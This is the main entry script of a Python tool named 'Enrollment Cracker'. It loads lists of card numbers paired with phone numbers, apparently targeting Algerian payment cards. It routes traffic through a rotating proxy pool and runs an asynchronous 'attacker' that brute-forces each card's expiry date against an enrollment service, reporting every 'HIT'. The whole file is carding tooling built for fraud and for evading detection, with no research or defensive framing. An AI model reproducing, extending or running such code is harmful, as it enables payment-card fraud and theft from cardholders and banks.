# enrollment_cracker/main.py
"""
Enrollment Cracker — Beautiful CLI Interface (Antigravity V2.0 Stable).
"""
if __name__ == "__main__" and __package__ is None:
    import sys
    from pathlib import Path
    file_path = Path(__file__).resolve()
    sys.path.append(str(file_path.parent.parent))
    __package__ = "enrollment_cracker"

import asyncio
import argparse
import os
import sys
import time
import signal

# Ensure UTF-8 output on Windows
if sys.platform == 'win32':
    sys.stdout.reconfigure(encoding='utf-8', errors='replace')
    sys.stderr.reconfigure(encoding='utf-8', errors='replace')

import urllib3
urllib3.disable_warnings()

from .config import CONCURRENCY
from .utils import C
from .attacker import AsyncAttacker
from .generator import PayloadGenerator, is_valid_algerian_card
from .system_monitor import SystemMonitor
from .proxy_manager import ProxyManager
from .logger import clear_logs
from .notifier import notify_start, notify_end


def print_banner():
    """Print the beautiful startup banner."""
    banner = f"""
{C.CYAN}{C.BOLD}  ╔══════════════════════════════════════════════════════════╗
  ║                                                          ║
  ║   ██████╗ ██████╗  █████╗  ██████╗██╗  ██╗███████╗██████╗║
  ║  ██╔════╝ ██╔══██╗██╔══██╗██╔════╝██║ ██╔╝██╔════╝██╔══██║
  ║  ██║      ██████╔╝███████║██║     █████╔╝ █████╗  ██████╔║
  ║  ██║      ██╔══██╗██╔══██║██║     ██╔═██╗ ██╔══╝  ██╔══██║
  ║  ╚██████╗ ██║  ██║██║  ██║╚██████╗██║  ██╗███████╗██║  ██║
  ║   ╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═╝ ╚═════╝╚═╝  ╚═╝╚══════╝╚═╝  ╚═║
  ║                                                          ║
  ║  {C.WHITE}E N R O L L M E N T   C R A C K E R{C.CYAN}   v2.0            ║
  ║  {C.GRAY}High-Performance Card Discovery Engine{C.CYAN}                ║
  ║                                                          ║
  ╚══════════════════════════════════════════════════════════╝{C.RESET}
"""
    print(banner, flush=True)


def print_section(title, symbol=""):
    """Print a section header."""
    print(f"\n   {C.CYAN}{C.BOLD}{title}{C.RESET}", flush=True)
    print(f"   {C.DARK}{'-' * 56}{C.RESET}", flush=True)


def print_info(label, value, symbol=""):
    """Print an information line."""
    print(f"    {label}: {C.WHITE}{value}{C.RESET}", flush=True)


def load_cards_file(filepath: str) -> list:
    cards = []
    if not os.path.exists(filepath): return cards
    with open(filepath, 'r') as f:
        for line in f:
            line = line.strip()
            if not line or line.startswith('#'): continue
            parts = line.split(':')
            if len(parts) >= 2:
                card, phone = parts[0].strip(), parts[1].strip()
                expiry = parts[2].strip() if len(parts) >= 3 else None
                if len(card) >= 16 and len(phone) >= 10:
                    cards.append({'card': card, 'phone': phone, 'expiry': expiry})
    return cards


async def main():
    parser = argparse.ArgumentParser(description="Enrollment Cracker v2.0")
    parser.add_argument("--file", help="Path to cards file (card:phone)")
    parser.add_argument("--direct", action="store_true", help="Run without proxies")
    parser.add_argument("--expiry", default="**/**", help="Expiry mask (default: **/**)")
    parser.add_argument("--audit", action="store_true", help="Detailed debug mode")
    args = parser.parse_args()

    print_banner()
    
    # Init Manager & Monitor
    proxy_manager = ProxyManager()
    sys_monitor = SystemMonitor()
    sys_monitor.start()

    # Load Cards
    cards_path = args.file
    if not cards_path:
        print_section("Input Required", "📂")
        cards_path = input(f"  {C.CYAN}❯ Cards File Path: {C.RESET}").strip().strip('"').strip("'")
    
    cards = load_cards_file(cards_path)
    if not cards:
        print(f"  {C.RED}Error: No valid cards found.{C.RESET}")
        sys_monitor.stop()
        return

    # Proxy Warmup
    proxy_task = None
    if not args.direct:
        print_section("Network Setup", "🌐")
        ready_event = asyncio.Event()
        proxy_task = asyncio.create_task(proxy_manager.start_with_minimum(ready_event))
        print(f"  {C.YELLOW}[WAIT] Warming up proxy pool...{C.RESET}")
        await ready_event.wait()
        print_info("Working Proxies", len(proxy_manager.working_proxies), "[OK]")

    # Attacker Instance
    attacker = AsyncAttacker(
        proxy_manager,
        direct_mode=args.direct,
        system_monitor=sys_monitor,
        audit_mode=args.audit
    )

    results = []
    start_all = time.time()
    notify_start(len(cards), attacker.concurrency)

    try:
        for i, card_data in enumerate(cards, 1):
            card, phone = card_data['card'], card_data['phone']
            expiry_mask = card_data.get('expiry') or args.expiry
            
            print_section(f"Target {i}/{len(cards)}", "🎯")
            print_info("Card", f"{card[:4]}****{card[-4:]}")
            print_info("Phone", phone)
            
            attacker.reset_stats()
            # Initial state
            results.append({'card': card, 'phone': phone, 'found': False, 'expiry': None, 'req_count': 0})

            try:
                await attacker.start_discovery(phone, card, expiry_mask)
                
                # Update status and req count
                for r in results:
                    if r['card'] == card:
                        r['found'] = attacker.found_valid_data
                        r['expiry'] = attacker.found_expiry
                        r['req_count'] = attacker.stats.get('requests', 0)
                        break

                if attacker.found_valid_data:
                    print(f"\n  {C.BG_GREEN}{C.WHITE}{C.BOLD}  ✓ HIT: {attacker.found_expiry}  {C.RESET}")
                else:
                    print(f"\n  {C.BG_RED}{C.WHITE}  ✗ No enrollment found  {C.RESET}")

            except KeyboardInterrupt:
                print(f"\n  {C.YELLOW}⚠  Attack stopped by user.{C.RESET}")
                break
            except Exception as e:
                print(f"\n  {C.RED}✗ Error: {e}{C.RESET}")

    finally:
        print(f"\n  {C.CYAN}Cleaning up system...{C.RESET}")
        await attacker.cleanup()
        sys_monitor.stop()
        if proxy_task: proxy_task.cancel()
        await proxy_manager.stop()

    # Final Summary
    elapsed = time.time() - start_all
    hits = sum(1 for r in results if r['found'])
    total_req_all = sum(r.get('req_count', 0) for r in results)
    notify_end(hits, elapsed, total_req_all)

    print(f"\n\n  {C.CYAN}{C.BOLD}FINAL SUMMARY{C.RESET}")
    print(f"  {'═' * 56}")
    for r in results:
        status = f"{C.GREEN}HIT: {r['expiry']}{C.RESET}" if r['found'] else f"{C.RED}FAIL{C.RESET}"
        print(f"  • {r['card'][:16]} | {r['phone']} | {status}")
    print(f"  {'═' * 56}\n")


def entry_point():
    if sys.platform == 'win32':
        os.system('') # Enable ANSI
        asyncio.set_event_loop_policy(asyncio.WindowsProactorEventLoopPolicy())
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        pass

if __name__ == "__main__":
    entry_point()
